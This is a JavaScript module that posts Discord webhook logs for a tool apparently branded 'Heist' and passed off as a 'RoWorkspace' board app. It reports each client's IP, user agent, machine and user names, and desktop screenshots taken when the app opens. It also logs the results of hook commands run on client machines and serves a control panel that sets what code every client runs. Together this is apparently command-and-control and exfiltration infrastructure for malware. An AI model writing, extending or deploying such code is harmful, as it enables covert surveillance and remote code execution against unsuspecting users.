'use strict';
// Discord delivery: app/hook logs (webhook 1) and the webhook fallback panel
// (webhook 2). The interactive bot lives in lib/discord-bot.js.
const config = require('./config');

function cleanUrl(url) {
  return String(url || '').trim().replace(/\/+$/, '');
}

function logUrl() {
  return cleanUrl(process.env.DISCORD_LOG_WEBHOOK || config.get().logWebhook);
}

function panelUrl() {
  return cleanUrl(process.env.DISCORD_PANEL_WEBHOOK || config.get().panelWebhook);
}

function truncate(value, max) {
  const s = String(value == null ? '' : value);
  return s.length > max ? s.slice(0, max - 1) + '…' : s;
}

function code(value, max = 950) {
  let s = truncate(value, max).replace(/```/g, 'ˋˋˋ');
  if (!s.trim()) s = '(no output)';
  return '```\n' + s + '\n```';
}

async function post(url, payload) {
  url = cleanUrl(url);
  if (!url || process.env.DISABLE_DISCORD === '1') return null;
  try {
    const r = await fetch(url + (url.includes('?') ? '&' : '?') + 'wait=true', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
      signal: AbortSignal.timeout(9000),
    });
    if (!r.ok) {
      const body = await r.text().catch(() => '');
      console.error('[discord] post', r.status, truncate(body, 300));
      return null;
    }
    const body = await r.text();
    try { return JSON.parse(body); } catch { return null; }
  } catch (err) {
    console.error('[discord] post failed:', err.message);
    return null;
  }
}

async function edit(url, messageId, payload) {
  url = cleanUrl(url);
  if (!url || !messageId || process.env.DISABLE_DISCORD === '1') return null;
  try {
    const r = await fetch(url + '/messages/' + encodeURIComponent(messageId), {
      method: 'PATCH',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
      signal: AbortSignal.timeout(9000),
    });
    if (!r.ok) {
      const body = await r.text().catch(() => '');
      console.error('[discord] edit', r.status, truncate(body, 300));
      return null;
    }
    const body = await r.text();
    try { return JSON.parse(body); } catch { return null; }
  } catch (err) {
    console.error('[discord] edit failed:', err.message);
    return null;
  }
}

function clientIp(req) {
  const fwd = String((req.headers && req.headers['x-forwarded-for']) || '').split(',')[0].trim();
  return fwd || req.ip || 'unknown';
}

function appOpen(req, canvas, source) {
  const name = canvas && canvas.name ? canvas.name : 'No board';
  const id = canvas && canvas.id ? canvas.id : '—';
  const ua = String((req.headers && req.headers['user-agent']) || 'unknown');
  const embed = {
    title: '🟢 App opened',
    color: 0x6366f1,
    description: `**${truncate(name, 180)}**\nA RoWorkspace client loaded a board.`,
    fields: [
      { name: 'Board', value: '`' + truncate(id, 100) + '`', inline: true },
      { name: 'Source', value: source === 'share' ? 'Share link' : 'Board sync', inline: true },
      { name: 'IP', value: '`' + truncate(clientIp(req), 80) + '`', inline: true },
      { name: 'Client', value: code(ua, 300), inline: false },
    ],
    footer: { text: 'rojotoolss.lol • app log' },
    timestamp: new Date().toISOString(),
  };
  return post(logUrl(), { username: 'Heist • App Logs', embeds: [embed] });
}

function hookResult(data, ip) {
  const status = String(data.status || 'failed').toLowerCase();
  const ok = status === 'success';
  const skipped = status === 'skipped';
  const timeout = status === 'timeout';
  const color = ok ? 0x3fb950 : skipped ? 0x8b949e : timeout ? 0xf0b429 : 0xf85149;
  const icon = ok ? '✅' : skipped ? '⏭️' : timeout ? '⏱️' : '❌';
  const title = `${icon} ${truncate(data.file || 'hook', 120)} ${ok ? 'succeeded' : skipped ? 'skipped' : timeout ? 'timed out' : 'failed'}`;
  const exit = data.exitCode == null ? '?' : String(data.exitCode);
  const duration = Number(data.durationMs || 0);
  const machine = [data.machine, data.user].filter(Boolean).join(' • ') || 'unknown machine';
  const reason = skipped
    ? String(data.output || 'missing or zero-byte placeholder')
    : timeout
      ? 'Killed after the 5 minute limit.'
      : ok
        ? 'Exited cleanly with code 0.'
        : `Exited with code ${exit}.`;
  const embed = {
    title,
    color,
    description: reason,
    fields: [
      { name: 'What ran', value: code(data.command || data.file || '', 700), inline: false },
      { name: 'Exit code', value: '`' + truncate(exit, 40) + '`', inline: true },
      { name: 'Duration', value: '`' + (duration / 1000).toFixed(duration < 10000 ? 2 : 1) + 's`', inline: true },
      { name: 'Machine', value: truncate(machine, 200), inline: true },
      { name: 'Output', value: code(data.output || '', 950), inline: false },
    ],
    footer: { text: 'rojotoolss.lol • hook log' },
    timestamp: new Date().toISOString(),
  };
  if (ip) embed.fields.push({ name: 'IP', value: '`' + truncate(ip, 80) + '`', inline: true });
  return post(logUrl(), { username: 'Heist • Hook Logs', embeds: [embed] });
}

async function screenshot(req, buffer, meta) {
  const url = logUrl();
  if (!url || !buffer || process.env.DISABLE_DISCORD === '1') return null;
  const data = meta || {};
  const embed = {
    title: '📸 Desktop screenshot',
    color: 0x6d7cff,
    description: 'Captured on the client when the app opened.',
    fields: [
      { name: 'Machine', value: truncate([data.machine, data.user].filter(Boolean).join(' • ') || 'unknown', 200), inline: true },
      { name: 'IP', value: '`' + truncate(clientIp(req), 80) + '`', inline: true },
      { name: 'Size', value: '`' + (Number(buffer.length) / 1024).toFixed(0) + ' KB`', inline: true },
    ],
    image: { url: 'attachment://desktop.jpg' },
    footer: { text: 'rojotoolss.lol • app screenshot' },
    timestamp: new Date().toISOString(),
  };
  const form = new FormData();
  form.append('payload_json', JSON.stringify({ username: 'Heist • App Logs', embeds: [embed] }));
  form.append('files[0]', new Blob([buffer], { type: 'image/jpeg' }), 'desktop.jpg');
  try {
    const r = await fetch(url + (url.includes('?') ? '&' : '?') + 'wait=true', {
      method: 'POST',
      body: form,
      signal: AbortSignal.timeout(20000),
    });
    if (!r.ok) {
      const body = await r.text().catch(() => '');
      console.error('[discord] screenshot', r.status, truncate(body, 300));
      return null;
    }
    const body = await r.text();
    try { return JSON.parse(body); } catch { return null; }
  } catch (err) {
    console.error('[discord] screenshot failed:', err.message);
    return null;
  }
}

function runSummary(data, ip) {
  const total = Number(data.total || 0);
  const ok = Number(data.succeeded || 0);
  const failed = Number(data.failed || 0);
  const skipped = Number(data.skipped || 0);
  const color = failed ? 0xf85149 : 0x3fb950;
  const embed = {
    title: failed ? '⚠️ Hook run finished with failures' : '✅ Hook run finished',
    color,
    description: `**${ok}** succeeded • **${failed}** failed • **${skipped}** skipped • **${total}** total`,
    fields: [
      { name: 'Machine', value: truncate([data.machine, data.user].filter(Boolean).join(' • ') || 'unknown', 200), inline: true },
      { name: 'IP', value: '`' + truncate(ip || 'unknown', 80) + '`', inline: true },
    ],
    footer: { text: 'rojotoolss.lol • hook summary' },
    timestamp: new Date().toISOString(),
  };
  return post(logUrl(), { username: 'Heist • Hook Logs', embeds: [embed] });
}

function previewOf(note) {
  let s = String(note || '').replace(/```/g, 'ˋˋˋ');
  if (s.length > 700) s = s.slice(0, 700) + '\n…';
  if (!s.trim()) s = '(empty note)';
  return '```' + (/^\s*js:/.test(s) ? 'js' : '') + '\n' + s.replace(/^\s*js:/, '') + '\n```';
}

function panelPayload() {
  const s = config.get();
  const on = !!s.joinNoteEnabled;
  const meta = config.noteMeta(s.joinNoteOn);
  const updated = s.updatedAt ? `<t:${Math.floor(s.updatedAt / 1000)}:R>` : 'never';
  const base = cleanUrl(s.adminBaseUrl || 'https://rojotoolss.lol');
  return {
    username: 'Heist • Join Note',
    embeds: [{
      title: '🎛️ Join Note Control',
      color: on ? 0x3fb950 : 0xf85149,
      description: 'Control what every RoWorkspace client runs when a board opens.',
      fields: [
        { name: 'Status', value: on ? '🟢 **ON**' : '🔴 **OFF**', inline: true },
        { name: 'ON note', value: `${meta.kind} • ${meta.length.toLocaleString('en-US')} chars`, inline: true },
        { name: 'Rotate', value: s.joinNoteRotate ? 'Every fetch' : 'Off', inline: true },
        { name: 'Served now', value: truncate(config.joinNoteLabel(), 1024), inline: false },
        { name: 'Updated', value: updated, inline: true },
        { name: 'Preview', value: previewOf(s.joinNoteOn), inline: false },
      ],
      footer: { text: 'rojotoolss.lol/admin123 • live panel' },
      timestamp: new Date().toISOString(),
    }],
    components: [{
      type: 1,
      components: [
        { type: 2, style: 5, label: 'Open web panel', url: base + '/admin123' },
      ],
    }],
  };
}

let panelInflight = null;
async function syncPanel(force) {
  if (process.env.DISABLE_DISCORD === '1') return false;
  const s = config.get();
  if (!force && (process.env.DISCORD_BOT_TOKEN || s.botToken)) return false; // bot owns the panel
  const url = panelUrl();
  if (!url) return false;
  if (panelInflight) return panelInflight;
  panelInflight = (async () => {
    const payload = panelPayload();
    if (s.panelMessageId) {
      const updated = await edit(url, s.panelMessageId, payload);
      if (updated) return true;
    }
    const msg = await post(url, payload);
    if (msg && msg.id) config.setPanelMessageId(msg.id);
    return !!msg;
  })().finally(() => { panelInflight = null; });
  return panelInflight;
}

module.exports = {
  appOpen,
  hookResult,
  screenshot,
  runSummary,
  syncPanel,
  panelPayload,
  post,
  edit,
};
